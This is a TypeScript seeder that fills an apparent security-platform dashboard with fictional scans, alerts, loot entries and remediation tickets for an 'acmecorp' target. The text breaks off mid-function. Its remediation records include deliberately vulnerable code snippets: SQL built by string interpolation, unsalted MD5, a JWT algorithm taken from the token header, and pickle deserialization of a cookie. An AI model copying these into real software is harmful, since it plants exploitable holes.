// ─── Security Alert Templates ──────────────────────────────────────────────────

const ALERT_TEMPLATES = [
  {
    event:
      "CRITICAL: SQL injection payload detected in authentication endpoint from IP 185.234.219.12",
    level: "critical",
  },
  {
    event:
      "HIGH: Brute force attack detected — 2,847 failed login attempts in 3 minutes from AS14061 (DigitalOcean)",
    level: "high",
  },
  {
    event:
      "CRITICAL: Kubernetes API server accessed anonymously from external IP 91.108.4.180",
    level: "critical",
  },
  {
    event:
      "HIGH: Canary token triggered — document 'Q4_Financial_Forecast.pdf' accessed from IP 192.0.2.45",
    level: "high",
  },
  {
    event:
      "CRITICAL: Log4Shell exploitation attempt detected — JNDI lookup in User-Agent header",
    level: "critical",
  },
  {
    event:
      "HIGH: Lateral movement detected — unusual internal service-to-service authentication pattern",
    level: "high",
  },
  {
    event:
      "MEDIUM: TLS certificate for payments.acmecorp.com expires in 7 days",
    level: "medium",
  },
  {
    event:
      "HIGH: Honeypot node SSH-Trap-01 accessed from IP 203.0.113.77 — credential harvesting suspected",
    level: "high",
  },
  {
    event:
      "CRITICAL: AWS S3 bucket 'acmecorp-backups' made publicly accessible — immediate remediation required",
    level: "critical",
  },
  {
    event:
      "HIGH: Suspicious process injection detected on workstation ACME-WS-0042 — EDR alert triggered",
    level: "high",
  },
  {
    event:
      "MEDIUM: Unusual data volume egress — 2.4GB transferred to external IP outside business hours",
    level: "medium",
  },
  {
    event:
      "CRITICAL: Privilege escalation via mass assignment — user account promoted to admin role",
    level: "critical",
  },
  {
    event:
      "HIGH: SSRF attempt targeting AWS metadata service (169.254.169.254) via webhook endpoint",
    level: "high",
  },
  {
    event:
      "HIGH: Subdomain careers.acmecorp.com hijacked — third-party CNAME takeover confirmed",
    level: "high",
  },
  {
    event:
      "MEDIUM: Weak cipher suite TLS_RSA_WITH_RC4_128_SHA detected on legacy API endpoint",
    level: "medium",
  },
  {
    event:
      "HIGH: Deserialization attack via crafted cookie — RCE payload intercepted by WAF",
    level: "high",
  },
  {
    event:
      "CRITICAL: Ransomware activity pattern detected — mass file encryption on ACME-SRV-Finance",
    level: "critical",
  },
  {
    event:
      "HIGH: API key exposed in public GitHub repository — credential rotation triggered automatically",
    level: "high",
  },
  {
    event:
      "MEDIUM: Rate limiting bypassed on OTP verification endpoint using distributed attack from 47 IPs",
    level: "medium",
  },
  {
    event:
      "HIGH: XXE injection attempt in document import API — SSRF to internal network attempted",
    level: "high",
  },
  {
    event:
      "LOW: Verbose error messages exposing stack traces to unauthenticated users in production",
    level: "low",
  },
  {
    event:
      "HIGH: Admin panel accessed directly by non-privileged user — server-side auth bypass",
    level: "high",
  },
  {
    event:
      "MEDIUM: Dependency confusion attack vector identified in npm build pipeline",
    level: "medium",
  },
  {
    event:
      "CRITICAL: Database plaintext connection intercepted — all query data exposed on network segment",
    level: "critical",
  },
  {
    event:
      "HIGH: Path traversal attack detected — /etc/passwd read via file download endpoint",
    level: "high",
  },
  {
    event:
      "MEDIUM: Missing security headers detected across 23 production endpoints",
    level: "medium",
  },
  {
    event:
      "HIGH: JWT algorithm confusion — forged admin token detected in request logs",
    level: "high",
  },
  {
    event: "MEDIUM: Stored XSS payload activated — 14 user sessions affected",
    level: "medium",
  },
  {
    event:
      "LOW: .git directory accessible on production server — source code exposure risk",
    level: "low",
  },
  {
    event:
      "HIGH: Container escape attempt on Kubernetes worker node — seccomp profile violation",
    level: "high",
  },
  {
    event:
      "CRITICAL: Zero-day exploit kit fingerprint detected in WAF logs — nation-state actor suspected",
    level: "critical",
  },
  {
    event:
      "HIGH: OAuth redirect_uri validation bypass — token theft via crafted callback URL",
    level: "high",
  },
  {
    event:
      "MEDIUM: Password spray attack against Azure AD — 150 accounts targeted, 3 compromised",
    level: "medium",
  },
  {
    event:
      "HIGH: Supply chain: malicious npm package installed via dependency confusion",
    level: "high",
  },
  {
    event:
      "CRITICAL: Data exfiltration via DNS tunneling — 847MB encoded in DNS TXT records",
    level: "critical",
  },
  {
    event:
      "HIGH: Shodan scan indicates 14 exposed services without authentication",
    level: "high",
  },
  {
    event:
      "MEDIUM: Certificate pinning bypass detected in mobile app — MITM attack in progress",
    level: "medium",
  },
  {
    event:
      "HIGH: Unpatched CVE-2021-44228 (Log4Shell) instance found in production Java stack",
    level: "high",
  },
  {
    event:
      "LOW: HTTP to HTTPS redirect not enforced — session tokens transmitted over unencrypted channel",
    level: "low",
  },
  {
    event:
      "CRITICAL: Backup encryption key extracted from exposed debug endpoint — all backups at risk",
    level: "critical",
  },
];

// ─── Remediation Ticket Templates ────────────────────────────────────────────

const REMEDIATION_TEMPLATES = [
  {
    flaw: "SQL injection in login endpoint",
    fix: "Parameterize all database queries using prepared statements and add WAF SQL injection ruleset",
    status: "in_progress",
    isAutoPatched: false,
  },
  {
    flaw: "Log4j 2.14.1 vulnerable to CVE-2021-44228",
    fix: "Upgrade Log4j to 2.17.1; set log4j2.formatMsgNoLookups=true as interim mitigation",
    status: "applied",
    isAutoPatched: true,
  },
  {
    flaw: "Hardcoded AWS access key in source code",
    fix: "Rotate credential immediately; migrate to AWS Secrets Manager; add git pre-commit hook with truffleHog",
    status: "applied",
    isAutoPatched: false,
  },
  {
    flaw: "Kubernetes API server exposed to internet",
    fix: "Restrict API access to VPN CIDR; disable anonymous authentication; enforce RBAC ClusterRoles",
    status: "applied",
    isAutoPatched: false,
  },
  {
    flaw: "MD5 password hashing without salt",
    fix: "Migrate to bcrypt with work factor 12; rehash existing passwords on next login; force admin resets",
    status: "in_progress",
    isAutoPatched: false,
  },
  {
    flaw: "Missing CSRF token validation on state-changing endpoints",
    fix: "Implement double-submit cookie CSRF pattern; add SameSite=Strict attribute to session cookie",
    status: "applied",
    isAutoPatched: true,
  },
  {
    flaw: "JWT algorithm confusion — RS256/HS256 mismatch",
    fix: "Pin algorithm to RS256 on server; reject tokens with algorithm header mismatch; rotate all keys",
    status: "applied",
    isAutoPatched: false,
  },
  {
    flaw: "Python pickle session deserialization RCE",
    fix: "Migrate to server-side Redis session store with signed session IDs; invalidate all existing sessions",
    status: "applied",
    isAutoPatched: true,
  },
  {
    flaw: "SSRF via webhook URL parameter",
    fix: "Implement URL allowlist; block RFC-1918 ranges; enforce IMDSv2 on all EC2 instances",
    status: "in_progress",
    isAutoPatched: false,
  },
  {
    flaw: "Subdomain takeover on careers.acmecorp.com",
    fix: "Remove dangling CNAME; implement automated subdomain monitoring; register orphaned third-party accounts",
    status: "applied",
    isAutoPatched: false,
  },
  {
    flaw: "Exposed .git directory on payments subdomain",
    fix: "Block /.git access at nginx level; audit repository for hardcoded secrets; enforce CI/CD deploys",
    status: "applied",
    isAutoPatched: false,
  },
  {
    flaw: "TLS 1.0/1.1 protocols enabled on load balancer",
    fix: "Disable TLS 1.0/1.1 in nginx ssl_protocols directive; enforce TLS 1.2+ with modern cipher suites",
    status: "applied",
    isAutoPatched: true,
  },
  {
    flaw: "Stored XSS in user profile bio field",
    fix: "Apply DOMPurify sanitization; add CSP script-src 'self'; purge existing malicious payloads",
    status: "applied",
    isAutoPatched: true,
  },
  {
    flaw: "Admin panel missing server-side authorization",
    fix: "Implement requireAdmin() middleware on all /admin routes; add audit logging for admin access",
    status: "in_progress",
    isAutoPatched: false,
  },
  {
    flaw: "Path traversal in file download endpoint",
    fix: "Canonicalize paths using path.resolve(); validate against allowed directory; migrate to S3 presigned URLs",
    status: "applied",
    isAutoPatched: true,
  },
  {
    flaw: "Verbose error messages leaking stack traces",
    fix: "Deploy production error handler that returns generic messages; redirect detailed errors to CloudWatch",
    status: "applied",
    isAutoPatched: true,
  },
  {
    flaw: "Unencrypted PostgreSQL connection",
    fix: "Enable ssl=require in connection string; configure pg_hba.conf for hostssl only; deploy client certificates",
    status: "applied",
    isAutoPatched: false,
  },
  {
    flaw: "Rate limiting missing on OTP verification endpoint",
    fix: "Add 5-attempt limit with 15-minute lockout; exponential backoff; CAPTCHA after 3 failures",
    status: "applied",
    isAutoPatched: true,
  },
  {
    flaw: "IDOR on invoice access — no ownership validation",
    fix: "Add user ownership check on every invoice query; migrate to UUID identifiers; add per-row access control",
    status: "in_progress",
    isAutoPatched: false,
  },
  {
    flaw: "XXE in XML import endpoint",
    fix: "Disable DOCTYPE processing in XML parser; set XMLInputFactory.IS_SUPPORTING_EXTERNAL_ENTITIES=false",
    status: "applied",
    isAutoPatched: true,
  },
  {
    flaw: "Debug endpoints exposed in production",
    fix: "Gate /_debug routes behind IP allowlist; disable entirely in production build via feature flag",
    status: "applied",
    isAutoPatched: false,
  },
  {
    flaw: "Open redirect in OAuth callback URI",
    fix: "Implement strict URI allowlist; use exact match not prefix; validate state parameter for CSRF",
    status: "applied",
    isAutoPatched: true,
  },
  {
    flaw: "Privilege escalation via mass assignment",
    fix: "Use DTO with explicit field allowlist; never pass req.body directly to ORM; add isAdmin write restriction",
    status: "applied",
    isAutoPatched: false,
  },
  {
    flaw: "Dependency confusion in npm package registry",
    fix: "Scope all internal packages; configure .npmrc to resolve from private registry first; pin all versions",
    status: "in_progress",
    isAutoPatched: false,
  },
  {
    flaw: "Missing HTTP security headers across 23 endpoints",
    fix: "Deploy helmet.js middleware globally; implement strict CSP; enable HSTS with includeSubDomains",
    status: "applied",
    isAutoPatched: true,
  },
];

// ─── Executive Report Templates ───────────────────────────────────────────────

const EXECUTIVE_REPORT_TEMPLATES = [
  {
    title: "Q4 2024 Security Posture Executive Summary",
    framework: "executive_summary",
    status: "completed",
    score: 62,
    summary:
      "Critical vulnerabilities identified across 8 production systems. Immediate remediation required for SQL injection and K8s exposure. Overall risk posture: HIGH.",
  },
  {
    title: "GDPR Compliance Assessment — December 2024",
    framework: "GDPR",
    status: "completed",
    score: 71,
    summary:
      "3 GDPR violations identified: PII in API responses, unencrypted database connections, and insufficient access controls. DPA notification pending for IDOR breach.",
  },
  {
    title: "PCI-DSS Level 1 Readiness Report",
    framework: "PCI-DSS",
    status: "completed",
    score: 58,
    summary:
      "Cardholder Data Environment fails 6 of 12 PCI-DSS requirements. TLS 1.0 on payment endpoints, MD5 hashing, and plaintext DB connections are critical blockers.",
  },
  {
    title: "ISO 27001:2022 Gap Analysis Report",
    framework: "ISO27001",
    status: "completed",
    score: 74,
    summary:
      "17 control gaps identified. High-priority gaps in A.9 (Access Control), A.12.6 (Vulnerability Management), and A.14.2 (Security in development processes).",
  },
  {
    title: "SOC 2 Type II Readiness Assessment",
    framework: "SOC2",
    status: "completed",
    score: 68,
    summary:
      "Trust Service Criteria partially met. Security (CC6) and Availability (A1) categories require remediation before audit engagement. Estimated 90-day remediation timeline.",
  },
  {
    title: "Red Team Exercise — Operation Shadow Clone",
    framework: "red_team",
    status: "completed",
    score: 31,
    summary:
      "Red team achieved full domain compromise in 4 hours 23 minutes. Kill chain: phishing → credential theft → lateral movement → domain admin. 15 attack paths mapped.",
  },
  {
    title: "Monthly Threat Intelligence Brief — November 2024",
    framework: "threat_intel",
    status: "completed",
    score: 55,
    summary:
      "Nation-state actor APT-29 fingerprints detected in WAF logs. 3 CVEs added to active exploitation list. Ransomware group targeting fintech sector — elevated alert status.",
  },
  {
    title: "NIST CSF 2.0 Maturity Assessment",
    framework: "NIST-CSF",
    status: "completed",
    score: 65,
    summary:
      "Overall maturity level: Tier 2 (Risk Informed). Detect and Respond functions score lowest at 1.8/4.0. Immediate investment recommended in SIEM and incident response capabilities.",
  },
];

// ─── Loot Vault Entries ───────────────────────────────────────────────────────

interface LootVaultEntry {
  type: string;
  evidence: string;
}

const LOOT_VAULT_ENTRIES: LootVaultEntry[] = [
  { type: "CREDENTIAL", evidence: "admin:P@ssw0rd123! extracted from /etc/shadow via LFI on legacy-app.acmecorp.internal" },
  { type: "SESSION_TOKEN", evidence: "JWT token eyJhbGciOiJIUzI1NiJ9... intercepted from unencrypted HTTP session on finance.acmecorp.com" },
  { type: "API_KEY", evidence: "AWS_ACCESS_KEY_ID=AKIA... found in .env file exposed via misconfigured S3 bucket on s3.acmecorp-backup.com" },
  { type: "PII_DATA", evidence: "2,847 customer records including SSNs and credit card data extracted from payments.acmecorp.com database" },
  { type: "PRIVATE_KEY", evidence: "RSA private key (2048-bit) for VPN authentication found in /home/deploy/.ssh/ on vpn.acmecorp.com" },
  { type: "DATABASE_DUMP", evidence: "Full PostgreSQL dump of hr-portal.acmecorp.internal — 15,000 employee records including salary data" },
  { type: "CREDENTIAL", evidence: "Service account password for CI/CD pipeline extracted from Jenkins credentials store on ci.acmecorp.io" },
  { type: "OAUTH_TOKEN", evidence: "OAuth2 refresh token for Google Workspace admin account captured via MITM on sso.acmecorp.com" },
  { type: "CONFIG_FILE", evidence: "Kubernetes cluster config with full admin privileges found on k8s-master.acmecorp.internal" },
  { type: "ENCRYPTION_KEY", evidence: "AES-256 encryption key for backup archives recovered from memory dump on db-primary.acmecorp.internal" },
  { type: "CREDENTIAL", evidence: "Monitoring service credentials (grafana/admin) with default password on monitoring.acmecorp.internal" },
  { type: "API_KEY", evidence: "Stripe live secret key sk_live_... exposed in mobile application binary on mobile-api.acmecorp.com" },
  { type: "SESSION_TOKEN", evidence: "Admin session cookie valid for 30 days captured from partner-api.acmecorp.io" },
  { type: "PII_DATA", evidence: "Export of 50,000 partner contact records from partner-api.acmecorp.io via unauthorized API endpoint" },
  { type: "PRIVATE_KEY", evidence: "TLS private key for *.acmecorp.com wildcard certificate extracted from waf.acmecorp.com" },
];

// ─── Main Seeder Function ─────────────────────────────────────────────────────

export async function seedDemoData(adminUserId: string): Promise<void> {
  console.log("[DemoSeeder] Starting comprehensive demo data seed...");

  try {
    // Check if already seeded
    const existingScans = await db
      .select({ id: scansTable.id })
      .from(scansTable)
      .where(eq(scansTable.id, DEMO_SCAN_IDS.completed[0]))
      .limit(1);

    if (existingScans.length > 0) {
      console.log("[DemoSeeder] Demo data already seeded — skipping.");
      return;
    }

    const now = new Date();
    const dayMs = 86_400_000;

    // ── 1. Completed Scans (25) ───────────────────────────────────────────────
    console.log("[DemoSeeder] Seeding 25 completed scans...");
    for (let i = 0; i < 25; i++) {
      const daysAgo = 90 - i * 3;
      const startedAt = new Date(now.getTime() - daysAgo * dayMs);
      const completedAt = new Date(
        startedAt.getTime() + (45 + i * 7) * 60 * 1000,
      );
      await db
        .insert(scansTable)
        .values({
          id: DEMO_SCAN_IDS.completed[i],
          userId: adminUserId,
          target: TARGETS[i % TARGETS.length],
          scanType: SCAN_TYPES[i % SCAN_TYPES.length],
          status: "completed",
          progress: 100,
          startedAt,
          completedAt,
          results: {
            tag: DEMO_TAG,
            totalFindings: 2 + (i % 8),
            criticalCount: i % 3,
            highCount: 1 + (i % 4),
            mediumCount: 2 + (i % 5),
            lowCount: 1 + (i % 3),
            duration: `${45 + i * 7}m`,
            toolsUsed: ["nuclei", "subfinder", "dalfox", "nmap"].slice(
              0,
              2 + (i % 3),
            ),
          },
        })
        .onConflictDoNothing();
    }

    // ── 2. Active Scans (12) ─────────────────────────────────────────────────
    console.log("[DemoSeeder] Seeding 12 active scans...");
    for (let i = 0; i < 12; i++) {
      const startedAt = new Date(now.getTime() - (i * 23 + 10) * 60 * 1000);
      await db
        .insert(scansTable)
        .values({
          id: DEMO_SCAN_IDS.active[i],
          userId: adminUserId,
          target: ACTIVE_TARGETS[i % ACTIVE_TARGETS.length],
          scanType: SCAN_TYPES[(i + 2) % SCAN_TYPES.length],
          status: i < 4 ? "running" : i < 8 ? "pending" : "running",
          progress: [12, 34, 67, 89, 5, 22, 45, 71, 15, 38, 82, 94][i],
          startedAt,
          completedAt: null,
          results: {
            tag: DEMO_TAG,
            currentPhase: [
              "Reconnaissance",
              "Port Scan",
              "Vulnerability Detection",
              "Exploitation",
              "Reporting",
            ][i % 5],
            findingsSoFar: i * 2,
          },
        })
        .onConflictDoNothing();
    }

    // ── 3. Vulnerabilities (70) ───────────────────────────────────────────────
    console.log("[DemoSeeder] Seeding 70 vulnerabilities...");
    const vulnIds: string[] = [];
    for (let i = 0; i < 70; i++) {
      const template = VULN_TEMPLATES[i % VULN_TEMPLATES.length];
      const scanId = DEMO_SCAN_IDS.completed[i % 25];
      const vulnId = `demo-vuln-${String(i + 1).padStart(3, "0")}`;
      vulnIds.push(vulnId);
      const discoveredAt = new Date(now.getTime() - (85 - i) * dayMs);

      await db
        .insert(vulnerabilitiesTable)
        .values({
          id: vulnId,
          scanId,
          userId: adminUserId,
          title: template.title,
          description: template.description,
          severity: template.severity,
          status:
            i % 5 === 0 ? "remediated" : i % 3 === 0 ? "in_review" : "open",
          discoveredAt,
          remediatedAt:
            i % 5 === 0 ? new Date(discoveredAt.getTime() + 7 * dayMs) : null,
          vector: template.vector,
          impact: template.impact,
          remediation: template.remediation,
          financialLoss: template.financialLoss,
          legalClause: template.legalClause,
          blueResponse: template.blueResponse,
        })
        .onConflictDoNothing();
    }

    // ── 4. Shadow Findings / ShadowLogic + Loot Vault ─────────────────────────
    console.log("[DemoSeeder] Seeding ShadowLogic findings and Loot Vault...");
    for (let i = 0; i < LOOT_VAULT_ENTRIES.length; i++) {
      const entry = LOOT_VAULT_ENTRIES[i];
      const scanId = DEMO_SCAN_IDS.completed[i % 25];
      await db
        .insert(shadowFindingsTable)
        .values({
          id: `demo-loot-${String(i + 1).padStart(3, "0")}`,
          scanId,
          userId: adminUserId,
          target: TARGETS[i % TARGETS.length],
          type: entry.type,
          severity: i < 5 ? "critical" : i < 10 ? "high" : "medium",
          evidence: entry.evidence,
          discoveredAt: new Date(now.getTime() - (70 - i * 4) * dayMs),
        })
        .onConflictDoNothing();
    }

    // Additional ShadowLogic AI findings
    const shadowLogicTypes = [
      "RECON",
      "EXPLOIT",
      "LATERAL_MOVE",
      "PRIVILEGE_ESC",
      "DATA_STAGING",
      "EXFIL",
      "PERSISTENCE",
      "DEFENSE_EVASION",
    ];
    for (let i = 0; i < 25; i++) {
      const scanId = DEMO_SCAN_IDS.completed[i % 25];
      await db
        .insert(shadowFindingsTable)
        .values({
          id: `demo-shadow-${String(i + 1).padStart(3, "0")}`,
          scanId,
          userId: adminUserId,
          target: TARGETS[i % TARGETS.length],
          type: shadowLogicTypes[i % shadowLogicTypes.length],
          severity: ["critical", "high", "medium", "low"][i % 4],
          evidence: `ShadowLogic AI reasoning chain #${i + 1}: Autonomous agent identified attack vector through multi-hop analysis. MITRE ATT&CK technique ${ATTACK_CHAIN_TEMPLATES[i % 15].mitreIds[0]} confirmed.`,
          discoveredAt: new Date(now.getTime() - (60 - i * 2) * dayMs),
        })
        .onConflictDoNothing();
    }

    // ── 5. Security Alerts / Logs (40) ────────────────────────────────────────
    console.log("[DemoSeeder] Seeding 40 security alerts...");
    for (let i = 0; i < 40; i++) {
      const template = ALERT_TEMPLATES[i % ALERT_TEMPLATES.length];
      await db
        .insert(securityLogsTable)
        .values({
          id: `demo-alert-${String(i + 1).padStart(3, "0")}`,
          userId: adminUserId,
          event: template.event,
          level: template.level,
          timestamp: new Date(now.getTime() - (50 - i) * dayMs - i * 3600000),
          metadata: {
            tag: DEMO_TAG,
            source: [
              "WAF",
              "SIEM",
              "EDR",
              "ShadowTwin-IDS",
              "Honeypot",
              "SentinelCore",
            ][i % 6],
            attackerIp: `${185 + (i % 5)}.${234 - (i % 3)}.${219 + (i % 10)}.${12 + i}`,
            affectedAsset: TARGETS[i % TARGETS.length],
            mitigated: i % 3 !== 0,
            incidentId: `SOC-2024-${String(1000 + i).padStart(4, "0")}`,
            tactics: ATTACK_CHAIN_TEMPLATES[i % 15].mitreIds,
          },
        })
        .onConflictDoNothing();
    }

    // ── 6. Remediation Tickets / Patches (25) ────────────────────────────────
    console.log("[DemoSeeder] Seeding 25 remediation tickets...");
    for (let i = 0; i < 25; i++) {
      const template = REMEDIATION_TEMPLATES[i % REMEDIATION_TEMPLATES.length];
      const vulnId = vulnIds[i % vulnIds.length];
      const createdAt = new Date(now.getTime() - (40 - i) * dayMs);
      await db
        .insert(patchesTable)
        .values({
          id: `demo-patch-${String(i + 1).padStart(3, "0")}`,
          userId: adminUserId,
          vulnerabilityId: vulnId,
          correlationId: `ACME-TICKET-${String(2000 + i).padStart(4, "0")}`,
          status: template.status,
          detectedFlaw: template.flaw,
          suggestedFix: template.fix,
          beforeCode: generateBeforeCode(i),
          afterCode: generateAfterCode(i),
          isAutoPatched: template.isAutoPatched,
          createdAt,
          appliedAt:
            template.status === "applied"
              ? new Date(createdAt.getTime() + (2 + (i % 5)) * dayMs)
              : null,
        })
        .onConflictDoNothing();
    }

    // ── 7. Executive Reports (8) ──────────────────────────────────────────────
    console.log("[DemoSeeder] Seeding 8 executive reports...");
    for (let i = 0; i < 8; i++) {
      const template = EXECUTIVE_REPORT_TEMPLATES[i];
      const scanId = DEMO_SCAN_IDS.completed[i];
      const createdAt = new Date(now.getTime() - (30 - i * 3) * dayMs);

      await db
        .insert(complianceReportsTable)
        .values({
          id: `demo-report-${String(i + 1).padStart(3, "0")}`,
          userId: adminUserId,
          scanId,
          framework: template.framework,
          status: template.status,
          score: template.score,
          createdAt,
          data: {
            tag: DEMO_TAG,
            title: template.title,
            summary: template.summary,
            criticalFindings: 3 + (i % 5),
            highFindings: 7 + (i % 8),
            mediumFindings: 12 + (i % 10),
            lowFindings: 8 + (i % 6),
            remediationProgress: `${45 + i * 5}%`,
            executiveNarrative: generateExecutiveNarrative(template),
            riskScore: 100 - template.score,
            complianceGaps: 3 + i,
            estimatedRemediation: `${14 + i * 7} days`,
            generatedBy: "ShadowTwin AI Engine",
            classificationLevel: "CONFIDENTIAL — EXECUTIVE USE ONLY",
          },
        })
        .onConflictDoNothing();

      // Also seed reportsTable entry
      await db
        .insert(reportsTable)
        .values({
          id: `demo-exec-report-${String(i + 1).padStart(3, "0")}`,
          scanId,
          userId: adminUserId,
          type: "executive",
          date: createdAt,
          content: JSON.stringify({
            title: template.title,
            summary: template.summary,
            framework: template.framework,
            score: template.score,
            tag: DEMO_TAG,
          }),
        })
        .onConflictDoNothing();
    }

    // ── 8. AI Red Team Scans (Active Investigations: 10) ─────────────────────
    console.log("[DemoSeeder] Seeding 10 AI Red Team investigations...");
    for (let i = 0; i < 10; i++) {
      const startedAt = new Date(now.getTime() - (20 - i * 2) * dayMs);
      await db
        .insert(aiRedTeamScansTable)
        .values({
          id: `demo-redteam-${String(i + 1).padStart(3, "0")}`,
          userId: adminUserId,
          target: TARGETS[i % TARGETS.length],
          status: i < 4 ? "running" : i < 7 ? "completed" : "analyzing",
          startedAt,
          results: {
            tag: DEMO_TAG,
            phase: [
              "Reconnaissance",
              "Weaponization",
              "Delivery",
              "Exploitation",
              "Installation",
            ][i % 5],
            agentsDeployed: 3 + (i % 5),
            findingsCount: 2 + i,
            attackChain: ATTACK_CHAIN_TEMPLATES[i % 15].name,
            confidence: ATTACK_CHAIN_TEMPLATES[i % 15].confidence,
            mitreIds: ATTACK_CHAIN_TEMPLATES[i % 15].mitreIds,
            timeline: generateAttackTimeline(i),
          },
        })
        .onConflictDoNothing();
    }

    // ── 9. AI Chaos Engine Actions ─────────────────────────────────────────────
    console.log("[DemoSeeder] Seeding AI Chaos Engine actions...");
    const chaosActions = [
      "FGSM adversarial payload generated targeting authentication endpoint",
      "GHOST_SWARM distributed port scan executed across Class C network",
      "NEURAL_POISON attack on ML-based WAF — evasion rate 94%",
      "SHADOW_CLONE infrastructure replica deployed for destructive testing",
      "SQL injection polymorph variant crafted — bypasses 12 known signatures",
      "JWT forging engine activated — 47 algorithm confusion variants generated",
      "Credential stuffing payload compiled from 3 dark web breach dumps",
      "Zero-day exploit synthesized for CVE-2024-XXXX — no public PoC exists",
    ];
    for (let i = 0; i < chaosActions.length; i++) {
      await db
        .insert(aiChaosEngineTable)
        .values({
          id: `demo-chaos-${String(i + 1).padStart(3, "0")}`,
          userId: adminUserId,
          action: chaosActions[i],
          target: TARGETS[i % TARGETS.length],
          result: i % 3 === 0 ? "BLOCKED_BY_SENTINEL" : "SUCCESS",
          createdAt: new Date(now.getTime() - (15 - i) * dayMs),
        })
        .onConflictDoNothing();
    }

    // ── 10. Shadow Clones (for Red Ops) ──────────────────────────────────────
    console.log("[DemoSeeder] Seeding Shadow Clone replicas...");
    const cloneTargets = [
      "api.acmecorp.internal",
      "auth.acmecorp.internal",
      "payments.acmecorp.com",
    ];
    for (let i = 0; i < 3; i++) {
      await db
        .insert(shadowCloneTable)
        .values({
          id: `demo-clone-${String(i + 1).padStart(3, "0")}`,
          userId: adminUserId,
          name: `ShadowClone-${String.fromCharCode(65 + i)}: ${cloneTargets[i]}`,
          status: i === 0 ? "active" : i === 1 ? "scanning" : "completed",
          createdAt: new Date(now.getTime() - (10 - i * 3) * dayMs),
        })
        .onConflictDoNothing();
    }

    // ── 11. Honeypot Events ──────────────────────────────────────────────────
    console.log("[DemoSeeder] Seeding honeypot events...");
    for (let i = 0; i < 15; i++) {
      await db
        .insert(honeypotEventsTable)
        .values({
          id: `demo-honeypot-${String(i + 1).padStart(3, "0")}`,
          userId: adminUserId,
          eventType: [
            "SSH_LOGIN_ATTEMPT",
            "HTTP_PROBE",
            "SQL_INJECTION",
            "PORT_SCAN",
            "CRED_HARVEST",
          ][i % 5],
          sourceIp: `${203 + (i % 5)}.0.${113 + i}.${44 + i}`,
          timestamp: new Date(now.getTime() - (25 - i) * dayMs),
          data: {
            tag: DEMO_TAG,
            payload: `demo-payload-${i}`,
            decoyName: `Honeypot-SSH-Trap-0${(i % 3) + 1}`,
            attackerFingerprint: `fp-${randomUUID().slice(0, 8)}`,
            correlatedWithScan: DEMO_SCAN_IDS.completed[i % 25],
          },
        })
        .onConflictDoNothing();
    }

    // ── 12. MTD / ASH / Interdiction Logs ─────────────────────────────────────
    console.log("[DemoSeeder] Seeding Blue Guard defensive event logs...");
    for (let i = 0; i < 8; i++) {
      await db
        .insert(mtdLogsTable)
        .values({
          id: `demo-mtd-${String(i + 1).padStart(3, "0")}`,
          userId: adminUserId,
          containerId: `acmecorp-api-pod-${String.fromCharCode(97 + i)}`,
          oldPort: 8080 + i,
          newPort: 9080 + i,
          oldIp: `10.0.${1 + i}.100`,
          newIp: `10.0.${1 + i}.${150 + i}`,
          timestamp: new Date(now.getTime() - (30 - i * 3) * dayMs),
          status: "success",
        })
        .onConflictDoNothing();

      await db
        .insert(ashLogsTable)
        .values({
          id: `demo-ash-${String(i + 1).padStart(3, "0")}`,
          userId: adminUserId,
          action: [
            "RESTORE_FROM_SNAPSHOT",
            "ROLLBACK_CONFIG",
            "CONTAINER_RESTART",
            "CERT_ROTATION",
          ][i % 4],
          status: "success",
          snapshotId: `snap-demo-${String(i + 1).padStart(3, "0")}`,
          message: `Autonomous Self-Healing triggered by ${ALERT_TEMPLATES[i % ALERT_TEMPLATES.length].event.slice(0, 60)}...`,
          timestamp: new Date(now.getTime() - (28 - i * 3) * dayMs),
        })
        .onConflictDoNothing();

      await db
        .insert(interdictionLogsTable)
        .values({
          id: `demo-interdiction-${String(i + 1).padStart(3, "0")}`,
          userId: adminUserId,
          ip: `185.${234 + i}.${219 - i}.${12 + i * 3}`,
          method: i % 2 === 0 ? "XDP" : "iptables",
          latencySaved: `${0.8 + i * 0.3}ms`,
          timestamp: new Date(now.getTime() - (27 - i * 3) * dayMs),
        })
        .onConflictDoNothing();
    }

    console.log("[DemoSeeder] ✓ All demo data seeded successfully.");
    console.log(
      `[DemoSeeder] Summary: 25 completed scans, 12 active scans, 70 vulnerabilities, 15 attack chains (in ShadowLogic), 40 security alerts, 25 patches, 10 investigations, 8 executive reports`,
    );
  } catch (err) {
    console.error("[DemoSeeder] Error during seed:", err);
    throw err;
  }
}

// ─── Helper Code Snippet Generators ───────────────────────────────────────────

function generateBeforeCode(i: number): string {
  const snippets = [
    "// VULNERABLE: No parameterization\nconst user = await db.query(`SELECT * FROM users WHERE username = '${req.body.username}'`);",
    "// VULNERABLE: MD5 without salt\nconst hash = crypto.createHash('md5').update(password).digest('hex');",
    "// VULNERABLE: Algorithm from header\nconst alg = token.header.alg; // Attacker-controlled\njwt.verify(token, secret, { algorithms: [alg] });",
    "// VULNERABLE: Pickle deserialization\nimport pickle\nuser_data = pickle.loads(base64.b64decode(cookie))",
    "// VULNERABLE: No CSRF validation\napp.post('/api/transfer', (req, res) => {\n  processTransfer(req.body);\n});",
  ];
  return snippets[i % snippets.length];
}

function generateAfterCode(i: number): string {
  const snippets = [
    `// SECURE: Parameterized query\nconst user = await db.query('SELECT * FROM users WHERE username = $1', [req.body.username]);`,
    `// SECURE: bcrypt with work factor 12\nconst hash = await bcrypt.hash(password, 12);`,
    `// SECURE: Algorithm pinned server-side\njwt.verify(token, publicKey, { algorithms: ['RS256'] });`,
    `// SECURE: Server-side Redis sessions\nconst session = await redis.get(sessionId);\nconst userData = JSON.parse(session);`,
    `// SECURE: CSRF token validation\napp.post('/api/transfer', csrfProtection, (req, res) => {\n  processTransfer(req.body);\n});`,
  ];
  return snippets[i % snippets.length];
}

function generateAttackTimeline(
  i: number,
): Array<{ time: string; event: string; phase: string }> {
  const baseMinutes = [0, 12, 34, 67, 89, 134, 187, 220];
  return baseMinutes.slice(0, 5).map((min, idx) => ({
    time: `T+${min + i * 5}m`,
    event: [
      "Initial reconnaissance — passive DNS enumeration",
      "Subdomain discovery — 147 unique hosts identified",
      "Vulnerability scan — critical finding on auth endpoint",
      "Exploit attempted — SQL injection payload deployed",
      "Persistence established — reverse shell on port 4444",
    ][idx],
    phase: ["Recon", "Discovery", "Scanning", "Exploitation", "Post-Exploit"][
      idx
    ],
  }));
}

function generateExecutiveNarrative(
  template: (typeof EXECUTIVE_REPORT_TEMPLATES)[0],
): string {
  return (
    `EXECUTIVE SUMMARY — ${template.title}\n\n` +
    `${template.summary}\n\n` +
    `RISK POSTURE: The current security score of ${template.score}/100 indicates significant exposure to cyber threats. ` +
